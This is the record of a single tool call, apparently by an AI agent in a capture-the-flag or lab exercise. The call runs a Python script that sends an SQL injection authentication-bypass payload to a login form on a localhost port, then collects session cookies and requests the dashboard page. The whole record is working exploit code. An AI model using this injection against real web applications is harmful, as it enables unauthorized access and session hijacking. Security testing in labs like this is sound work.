# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n# success condition: WHERE username match OR true, AND password=md5(pass). construct: xxx' OR md5('zzz')=md5('zzz')\npw='zzz'\nm=hashlib.md5(pw.encode()).hexdigest()\nu=f\"xxx' OR md5('{pw}')='{m}'-- -\"\nprint('or-md5:',post(u,pw))\nfor c in cj: print('cookie',c.name,c.value)\ntry:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    b=r.read().decode()\n    print('dash',r.status,len(b),b[:250])\nexcept Exception as e: print('dash err',e)\nEOF","timeout":60},"identifier":"union_or_md5_login"}
```

